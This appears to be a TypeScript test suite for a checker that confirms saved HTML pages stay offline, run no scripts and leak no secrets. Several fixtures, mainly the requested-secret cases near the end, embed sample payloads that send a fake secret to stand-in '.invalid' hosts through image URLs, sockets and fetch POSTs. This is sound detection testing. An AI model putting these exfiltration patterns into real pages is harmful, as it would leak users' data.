// Every remote host here ends in ".invalid", which never resolves, and the browser under test can
// connect only to the sinkhole.
import assert from 'node:assert/strict'
import { execFileSync } from 'node:child_process'
import { createSocket } from 'node:dgram'
import { chmod, mkdir, mkdtemp, readdir, rm, writeFile } from 'node:fs/promises'
import { type AddressInfo, createServer } from 'node:net'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { after, before, test } from 'node:test'
import { setTimeout as sleep } from 'node:timers/promises'
import { fileURLToPath, pathToFileURL } from 'node:url'
import { type DevTools, type DevToolsEvent, withIsolatedChrome } from '../src/chrome.ts'
import {
  type BrowserSignal,
  type CheckOptions,
  checkOffline,
  watchPage,
} from '../src/open-offline.ts'
import { frame, loadPlantedFaults, POSITIONS, shell } from '../src/planted.ts'
import type { Finding } from '../src/scan.ts'
import { startSinkhole } from '../src/sinkhole.ts'

const BROWSER_TEST = { timeout: 120_000 }
const POLICY = `<meta http-equiv="content-security-policy" content="default-src 'none'; img-src data:; media-src data:; font-src data:; style-src 'unsafe-inline' data:; frame-src 'self' data:; base-uri 'none'; form-action 'none'">`

const page = (body: string, head = POLICY) => shell(body, head)
const framed = (body: string, head = POLICY, outerHead = POLICY) =>
  page(frame(page(body, head)), outerHead)

// Not a real credential: tests plant it and expect the check to find it.
const SECRET = 'FAKE-SECRET-not-a-password'
const SECRETS = [SECRET]

const saved = (name: string) => fileURLToPath(new URL(`../files/${name}`, import.meta.url))

let scratch = ''
before(async () => {
  scratch = await mkdtemp(join(tmpdir(), 'packmein-offline-test-'))
})
after(() => rm(scratch, { recursive: true, force: true }))

let written = 0
async function write(html: string): Promise<string> {
  written += 1
  const path = join(scratch, `${written}.html`)
  await writeFile(path, html)
  return path
}

const check = async (html: string, options?: CheckOptions): Promise<Finding[]> =>
  checkOffline(await write(html), options)

const BROWSER_SIGNALS: Record<BrowserSignal, true> = {
  sinkhole: true,
  'browser request': true,
  'browser script': true,
  'browser page': true,
  'content security policy': true,
}
const fromBrowser = (found: Finding[]) => found.filter(({ where }) => where in BROWSER_SIGNALS)
const fromScan = (found: Finding[]) => found.filter(({ where }) => !(where in BROWSER_SIGNALS))

function assertFound(found: Finding[], where: BrowserSignal, detail: string): void {
  assert.ok(
    found.some((finding) => finding.where === where && finding.detail.includes(detail)),
    `no finding at "${where}" about "${detail}" in ${JSON.stringify(found)}`,
  )
}

test(
  'the browser sends nothing past the sinkhole, whatever a file tries',
  BROWSER_TEST,
  async () => {
    const reached: string[] = []
    const web = createServer((socket) => {
      reached.push('TCP')
      socket.destroy()
    })
    const datagrams = createSocket('udp4').on('message', () => reached.push('UDP'))
    await new Promise<void>((done) => web.listen(0, '127.0.0.1', done))
    await new Promise<void>((done) => datagrams.bind(0, '127.0.0.1', done))
    try {
      const { port } = web.address() as AddressInfo
      const udpPort = datagrams.address().port
      const found = await check(
        page(
          `<img src="http://127.0.0.1:${port}/a"><img src="http://localhost:${port}/b">
<script>
fetch('http://fetch.invalid/').catch(() => {})
new WebSocket('ws://socket.invalid/')
new WebTransport('https://127.0.0.1:${udpPort}/').ready.catch(() => {})
const peer = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:${udpPort}' }] })
peer.createDataChannel('d')
peer.createOffer().then((offer) => peer.setLocalDescription(offer))
</script>`,
          '',
        ),
      )
      assert.deepEqual(reached, [])
      for (const to of [
        `127.0.0.1:${port}`,
        `localhost:${port}`,
        'fetch.invalid',
        'socket.invalid',
      ])
        assertFound(found, 'sinkhole', to)
    } finally {
      web.close()
      datagrams.close()
    }
  },
)

test('a correct file with ordinary links passes', BROWSER_TEST, async () => {
  assert.deepEqual(await checkOffline(saved('correct/page.html'), { secrets: SECRETS }), [])
})

for (const [position, pageWith] of Object.entries({ 'at the top': page, 'in a frame': framed })) {
  test(`a remote image that the policy blocks fails ${position}`, BROWSER_TEST, async () => {
    const found = await check(pageWith('<img src="http://blocked.invalid/a.png">'))
    assertFound(found, 'content security policy', 'img-src blocked http://blocked.invalid/a.png')
    assertFound(found, 'browser request', 'http://blocked.invalid/a.png')
    assert.deepEqual(
      found.filter((finding) => finding.where === 'sinkhole'),
      [],
    )
  })

  test(`a bare preconnect fails ${position}`, BROWSER_TEST, async () => {
    const found = await check(pageWith('<link rel="preconnect" href="https://early.invalid">'))
    assertFound(found, 'sinkhole', 'early.invalid:443')
  })

  test(`a remote srcset fails ${position}`, BROWSER_TEST, async () => {
    const found = await check(pageWith('<img srcset="http://set.invalid/b.png 1x">'))
    assertFound(found, 'browser request', 'http://set.invalid/b.png')
  })
}

test('a refresh tag fails', BROWSER_TEST, async () => {
  const refresh = '<meta http-equiv="refresh" content="0;url=http://refresh.invalid/">'
  const found = await check(page('', `${refresh}${POLICY}`))
  assertFound(found, 'sinkhole', 'refresh.invalid:80')
})

test('a reference placed before the policy tag fails', BROWSER_TEST, async () => {
  const found = await checkOffline(saved('faulty/load.remote-stylesheet.html'))
  assertFound(found, 'sinkhole', 'example.invalid:443')
})

test('a reference placed before the policy tag in a frame fails', BROWSER_TEST, async () => {
  const early = '<link rel="stylesheet" href="https://early.invalid/a.css">'
  const found = await check(framed('', `${early}${POLICY}`, ''))
  assertFound(found, 'sinkhole', 'early.invalid:443')
})

test('a file beside the saved one fails', BROWSER_TEST, async () => {
  const found = await check(page('<img src="sibling.png">', ''))
  assertFound(found, 'browser request', 'sibling.png')
})

interface RunningProcess {
  pid: number
  group: number
  command: string
}

function runningProcesses(): RunningProcess[] {
  const listing = execFileSync('ps', ['-A', '-ww', '-o', 'pid=,pgid=,command='], {
    encoding: 'utf8',
    maxBuffer: 2 ** 26,
  })
  return listing.split('\n').map((line) => {
    const [, pid, group, command = ''] = /^ *(\d+) +(\d+) (.*)$/.exec(line) ?? []
    return { pid: Number(pid), group: Number(group), command }
  })
}

/** The running processes that name `folder`; a browser's main process names its profile. */
const processesNaming = (folder: string) =>
  runningProcesses().filter(({ command }) => command.includes(folder))

/** Runs `use` with a new folder for temporary files, then expects it empty and no process on it. */
async function leavesNothingBehind(use: (tempRoot: string) => Promise<void>): Promise<void> {
  // Chrome puts a socket under this folder, and Linux limits the length of a socket's path.
  const folder = await mkdtemp(join(tmpdir(), 'pm-'))
  try {
    await use(folder)
    assert.deepEqual(await readdir(folder), [])
    assert.deepEqual(processesNaming(folder), [])
  } finally {
    await rm(folder, { recursive: true, force: true })
  }
}

test('a browser that stops answering fails in time and leaves nothing', BROWSER_TEST, async () => {
  const endless = page('<script>for (;;) {}</script>', '')
  await leavesNothingBehind((tempRoot) =>
    assert.rejects(
      check(endless, { timeLimitMs: 5000, tempRoot }),
      /did not finish within 5000 ms/,
    ),
  )
})

test('a folder is refused, with or without a closing slash', BROWSER_TEST, async () => {
  const folder = join(scratch, 'folder.html')
  await mkdir(folder)
  for (const path of [folder, `${folder}/`])
    await assert.rejects(checkOffline(path), /is not a regular file/)
})

test('a path with nothing at it is refused', BROWSER_TEST, async () => {
  await assert.rejects(checkOffline(join(scratch, 'absent.html')), /ENOENT/)
})

test('a file that cannot be opened fails and leaves nothing', BROWSER_TEST, async () => {
  const unreadable = await write(page(''))
  await chmod(unreadable, 0o000)
  await leavesNothingBehind((tempRoot) =>
    assert.rejects(checkOffline(unreadable, { tempRoot }), /could not open/),
  )
})

// Starts to ask for images only once it has loaded, and then never falls quiet.
const BUSY = page(
  "<script>addEventListener('load', () => setInterval(() => { new Image().src = 'http://busy.invalid/' + Math.random() }, 100))</script>",
  '',
)

/** Waits until `look` finds something. */
async function waitFor<T>(what: string, look: () => T | undefined): Promise<T> {
  const deadline = Date.now() + 60_000
  while (Date.now() < deadline) {
    const found = look()
    if (found !== undefined) return found
    await sleep(50)
  }
  throw new Error(`waited in vain for ${what}`)
}

// The main process leads the group of the others.
const isMain = ({ pid, group }: RunningProcess) => pid === group

/** Kills the process; false when it had already left. */
function kill(pid: number): boolean {
  try {
    return process.kill(pid, 'SIGKILL')
  } catch (error) {
    if ((error as NodeJS.ErrnoException).code === 'ESRCH') return false
    throw error
  }
}

/** Kills the processes that match among those of the browser whose profile is under `folder`. */
async function killInBrowser(
  folder: string,
  matches: (found: RunningProcess) => boolean,
): Promise<void> {
  const main = await waitFor('a browser', () => processesNaming(folder).find(isMain))
  let killedCount = 0
  for (const found of runningProcesses())
    if (found.group === main.pid && matches(found) && kill(found.pid)) killedCount += 1
  assert.ok(killedCount > 0, `found nothing to kill in the browser under ${folder}`)
}

const DEATHS = {
  'the browser dies': { matches: isMain, reason: /Chrome exited early/ },
  'the page crashes': {
    matches: ({ command }: RunningProcess) => command.includes('--type=renderer'),
    reason: /the page crashed/,
  },
}

/**
 * Watches the busy page, runs `afterLoad` once a request shows that it has loaded, and expects the
 * watch to fail for `reason` and to leave nothing behind.
 */
async function assertBusyPageFails(
  timeLimitMs: number,
  reason: RegExp,
  afterLoad: (tempRoot: string) => Promise<void> = async () => {},
): Promise<void> {
  const url = pathToFileURL(await write(BUSY)).href
  // The sinkhole is the test's own, so that it can tell when the page has loaded.
  const sinkhole = await startSinkhole()
  try {
    await leavesNothingBehind(async (tempRoot) => {
      const chromeOptions = { proxyPort: sinkhole.port, timeLimitMs, tempRoot }
      const watching = withIsolatedChrome(chromeOptions, (devTools) =>
        watchPage(devTools, url, () => sinkhole.attempts().length),
      )
      const rejected = assert.rejects(watching, reason)
      await waitFor('a request after the load', () => sinkhole.attempts()[0])
      await afterLoad(tempRoot)
      await rejected
    })
  } finally {
    await sinkhole.close()
  }
}

for (const [death, { matches, reason }] of Object.entries(DEATHS)) {
  test(`the check fails when ${death} after the page has loaded`, BROWSER_TEST, () =>
    assertBusyPageFails(90_000, reason, (tempRoot) => killInBrowser(tempRoot, matches)),
  )
}

// The limit leaves a slow browser the time to load the page: without that, no request arrives and
// the test fails.
test('a page that never falls quiet fails at the time limit', BROWSER_TEST, () =>
  assertBusyPageFails(20_000, /did not finish within 20000 ms/),
)

test('the check fails at once when the browser dies before the load', BROWSER_TEST, async () => {
  const endless = page('<script>for (;;) {}</script>', '')
  await leavesNothingBehind(async (tempRoot) => {
    const rejected = assert.rejects(
      check(endless, { tempRoot, timeLimitMs: 90_000 }),
      /Chrome exited early/,
    )
    await killInBrowser(tempRoot, isMain)
    await rejected
  })
})

/**
 * Stands in for a browser with one page. `react` runs as each command arrives and may send events;
 * a command it answers false to never gets an answer.
 */
function standInBrowser(
  react: (method: string, emit: (event: DevToolsEvent) => void) => boolean,
): DevTools {
  let emit: (event: DevToolsEvent) => void = () => {}
  return {
    closed: new AbortController().signal,
    listen: (listener) => {
      emit = listener
    },
    send<Result>(method: string) {
      const isAnswered = react(method, (event) => emit(event))
      if (!isAnswered) return new Promise<Result>(() => {})
      const answer = { targetId: 'target', sessionId: 'page', loaderId: 'load' }
      return Promise.resolve({ ...answer, documents: [], strings: [] } as Result)
    },
  }
}

const LOADED = { method: 'Page.loadEventFired', params: {}, sessionId: 'page' }
const CRASHED = { method: 'Inspector.targetCrashed', params: {}, sessionId: 'page' }
const DETACHED = { method: 'Target.detachedFromTarget', params: { sessionId: 'page' } }

const watch = (devTools: DevTools) => watchPage(devTools, 'file:///saved.html', () => 0)

// No file was found that makes Chrome take its own page away, so a stand-in browser says it did.
test('the check fails when the page is detached after the load', async () => {
  const devTools = standInBrowser((method, emit) => {
    if (method === 'Page.navigate')
      setImmediate(() => {
        emit(LOADED)
        emit(DETACHED)
      })
    return true
  })
  await assert.rejects(watch(devTools), /the page went away/)
})

/**
 * Watches a stand-in browser and expects the watch still to wait when a quiet second after a load
 * would long have passed. The detachment of the page then ends it.
 */
async function assertStillWaiting(react: Parameters<typeof standInBrowser>[0]): Promise<void> {
  let emitLater: (event: DevToolsEvent) => void = () => {}
  const devTools = standInBrowser((method, emit) => {
    emitLater = emit
    return react(method, emit)
  })
  let isSettled = false
  const watching = watch(devTools).finally(() => {
    isSettled = true
  })
  const rejected = assert.rejects(watching, /the page went away/)
  await sleep(1500)
  assert.equal(isSettled, false)
  emitLater(DETACHED)
  await rejected
}

test('a page that stops answering after the load does not pass', async () => {
  const asked: string[] = []
  await assertStillWaiting((method, emit) => {
    asked.push(method)
    if (method === 'Page.navigate') setImmediate(() => emit(LOADED))
    return method !== 'Runtime.evaluate'
  })
  // The wait was for that answer, and not for the load.
  assert.equal(asked.at(-1), 'Runtime.evaluate')
})

for (const command of ['Network.enable', 'Page.navigate']) {
  test(`a page that crashes and leaves ${command} unanswered fails the check at once`, {
    timeout: 5000,
  }, async () => {
    const devTools = standInBrowser((method, emit) => {
      if (method !== command) return true
      setImmediate(() => emit(CRASHED))
      return false
    })
    await assert.rejects(watch(devTools), /the page crashed/)
  })
}

test('a crash reported while the page is being set up fails the check', async () => {
  const devTools = standInBrowser((method, emit) => {
    if (method === 'Network.enable') emit(CRASHED)
    if (method === 'Page.navigate') setImmediate(() => emit(LOADED))
    return true
  })
  await assert.rejects(watch(devTools), /the page crashed/)
})

test('a load event from before the file was asked for does not end the wait', async () => {
  await assertStillWaiting((method, emit) => {
    if (method === 'Page.enable') emit(LOADED)
    return true
  })
})

test('a load that follows others after the load event is seen', BROWSER_TEST, async () => {
  const chain = `<script>let step = 0
const next = () => {
  step += 1
  new Image().src = 'http://step' + step + '.invalid/'
  if (step < 8) setTimeout(next, 300)
}
addEventListener('load', next)</script>`
  assertFound(await check(page(chain, '')), 'browser request', 'http://step8.invalid/')
})

test(
  'whatever the policy blocks is reported, also without a remote address',
  BROWSER_TEST,
  async () => {
    const inline = await check(page('<script>ran()</script><p onclick="ran()">x</p>'))
    assertFound(inline, 'content security policy', 'script-src-elem blocked something in the file')
    const embedded = '<object data="data:text/plain,x"></object>'
    assertFound(await check(page(embedded)), 'content security policy', 'object-src blocked data')
  },
)

test('a failure to clean up does not hide why the run failed', BROWSER_TEST, async () => {
  const tempRoot = await mkdtemp(join(tmpdir(), 'pm-'))
  const chromeOptions = { proxyPort: 1, timeLimitMs: 20_000, tempRoot }
  try {
    const run = withIsolatedChrome(chromeOptions, async () => {
      // The profile can then no longer be removed from its folder.
      await chmod(tempRoot, 0o500)
      throw new Error('the reason the run failed')
    })
    await assert.rejects(run, /the reason the run failed.*clean up/s)
  } finally {
    await chmod(tempRoot, 0o700)
    await rm(tempRoot, { recursive: true, force: true })
  }
})

// What the browser run shows nothing of, so only the static scan fails it. A failure here means the
// browser run now sees more.
const REFRESH = '<meta http-equiv="refresh" content="0;url=http://inner.invalid/">'
const shadow = (content: string) =>
  `<div><template shadowrootmode="open">${content}</template></div>`
const UNSEEN_BY_BROWSER = {
  'a dns-prefetch hint': page('<link rel="dns-prefetch" href="//lookup.invalid">'),
  'a refresh in a sandboxed frame': framed(REFRESH),
  'a refresh in a shadow template': page(shadow(REFRESH)),
  'a srcset candidate that is not picked': page(
    '<img srcset="data:image/gif;base64,R0lGODlhAQABAAAAACw= 1x, http://other.invalid/b.png 3x">',
    '',
  ),
  'a manifest after the policy tag': page('<link rel="manifest" href="http://app.invalid/m">'),
  'an icon without a policy': page('<link rel="icon" href="http://icon.invalid/i.png">', ''),
  'a font in a shadow template': page(
    shadow(
      '<style>@font-face{font-family:f;src:url(http://font.invalid/f)}p{font-family:f}</style><p>x</p>',
    ),
    '',
  ),
  'a sibling file framed in a sandboxed frame': framed(
    '<iframe src="sibling.html"></iframe>',
    '',
    '',
  ),
  'a form target and a link ping, never clicked': page(
    '<form action="http://form.invalid/"><button>go</button></form><a href="#a" ping="http://ping.invalid/">x</a>',
    '',
  ),
  'a delayed refresh': page('', `${REFRESH.replace('0;', '5;')}${POLICY}`),
  'a lazy image far below': page(
    '<div style="height: 100000px"></div><img loading="lazy" src="http://lazy.invalid/a">',
    '',
  ),
}

for (const [what, html] of Object.entries(UNSEEN_BY_BROWSER)) {
  test(`only the static scan fails ${what}`, BROWSER_TEST, async () => {
    const found = await check(html)
    assert.deepEqual(fromBrowser(found), [])
    assert.ok(fromScan(found).some(({ kind }) => kind === 'load'))
  })
}

const SCRIPT_PLACES = {
  'in a script element': '<script>1</script>',
  'in an event handler': '<img src="data:," onerror="1">',
  'in a javascript: frame address': '<iframe src="javascript:1"></iframe>',
  'in a frame without a sandbox': '<iframe srcdoc="<script>1</script>"></iframe>',
  'in a data: SVG object':
    '<object data="data:image/svg+xml,<svg xmlns=%27http://www.w3.org/2000/svg%27><script>1</script></svg>"></object>',
  'in a handler under a select element':
    '<select><div><img src="data:," onerror="1"></div></select>',
  'in a handler in a closed shadow root':
    '<div><template shadowrootmode="closed"><img src="data:," onerror="1"></template></div>',
  'that does not parse': '<script>(</script>',
  'that stops for a debugger': '<script>debugger</script>',
  "that takes the address of Chrome's error page":
    '<script>1\n//# sourceURL=chrome-error://x</script>',
}

for (const [place, html] of Object.entries(SCRIPT_PLACES)) {
  test(`a script ${place} fails the browser run`, BROWSER_TEST, async () => {
    assertFound(await check(page(html, '')), 'browser script', 'a script from')
  })
}

const ranScripts = (found: Finding[]) => found.filter(({ where }) => where === 'browser script')

test('a script that does not run is left to the policy and the scan', BROWSER_TEST, async () => {
  const handler = '<script>1</script><img src="data:," onerror="1">'
  for (const html of [
    page(handler),
    framed(handler, '', ''),
    page('<a href="javascript:1">x</a>', ''),
  ]) {
    const found = await check(html)
    assert.deepEqual(ranScripts(found), [])
    assert.ok(fromScan(found).some(({ kind }) => kind === 'script'))
  }
})

test("the scripts of Chrome's own error page are not the file's", BROWSER_TEST, async () => {
  const found = await check(page('', REFRESH))
  assertFound(found, 'sinkhole', 'inner.invalid:80')
  assert.deepEqual(ranScripts(found), [])
})

const searched = (html: string) => check(html, { secrets: SECRETS })
const CLOSED_ROOT = (content: string) =>
  `<div><template shadowrootmode="closed">${content}</template></div>`
// None of these writes the secret where the static scan can read it whole.
const SHOWN_SECRETS = {
  'in content that CSS puts together':
    '<style>p{--a:"FAKE-SECRET"}p::before{content:var(--a) "-not-a-password"}</style><p></p>',
  'in text that a script puts together':
    "<p></p><script>document.querySelector('p').append('FAKE-SECRET', '-not-a-password')</script>",
  'in the value a script gives an input':
    "<input><script>document.querySelector('input').value = ['FAKE-SECRET', 'not-a-password'].join('-')</script>",
  'in a closed shadow root': CLOSED_ROOT(
    '<style>p::before{content:"FAKE-SECRET" var(--b)}p{--b:"-not-a-password"}</style><p></p>',
  ),
  'in a frame': `<iframe sandbox="" srcdoc="<style>p{--a:'FAKE-SECRET'}p::before{content:var(--a) '-not-a-password'}</style><p></p>"></iframe>`,
}

for (const [place, html] of Object.entries(SHOWN_SECRETS)) {
  test(`the browser run finds a secret ${place}`, BROWSER_TEST, async () => {
    const found = await searched(page(html, ''))
    assert.deepEqual(
      fromScan(found).filter(({ kind }) => kind === 'secret'),
      [],
    )
    assertFound(found, 'browser page', 'secret 1')
  })
}

const ENCODED = SECRET.replaceAll('-', '%252D')
const REQUESTED_SECRETS = {
  'percent-encoded in an image address': `<img src="http://leak.invalid/?t=${ENCODED}">`,
  'in the fragment of an address': `<img src="http://leak.invalid/#${SECRET}">`,
  'in the address of a socket': `<script>new WebSocket('ws://socket.invalid/?t=' + ['FAKE', 'SECRET', 'not', 'a', 'password'].join('-'))</script>`,
  'in the body of a request':
    "<script>fetch('http://post.invalid/', { method: 'POST', body: ['FAKE-SECRET', 'not-a-password'].join('-') })</script>",
}

for (const [place, html] of Object.entries(REQUESTED_SECRETS)) {
  test(`the browser run finds a requested secret ${place}`, BROWSER_TEST, async () => {
    assertFound(await searched(page(html, '')), 'browser request', 'secret 1')
  })
}

test('an empty secret is refused', BROWSER_TEST, async () => {
  await assert.rejects(check(page(''), { secrets: [''] }), /empty secret/)
})

test('every faulty file fails when it is opened', BROWSER_TEST, async () => {
  const names = (await readdir(saved('faulty'))).filter((name) => name.endsWith('.html'))
  assert.ok(names.length > 0)
  for (const name of names) {
    const found = await checkOffline(saved(`faulty/${name}`))
    assert.ok(
      found.some(({ kind }) => kind === name.split('.')[0]),
      name,
    )
  }
})

for (const { name, kind, detail, html } of await loadPlantedFaults()) {
  test(`a planted fault fails when it is opened: ${name}`, BROWSER_TEST, async () => {
    await Promise.all(
      Object.entries(POSITIONS).map(async ([position, plant]) => {
        const found = await searched(plant(html))
        assert.ok(
          found.some((finding) => finding.kind === kind && finding.detail.includes(detail)),
          `${position}: no ${kind} finding about "${detail}" in ${JSON.stringify(found)}`,
        )
      }),
    )
  })
}
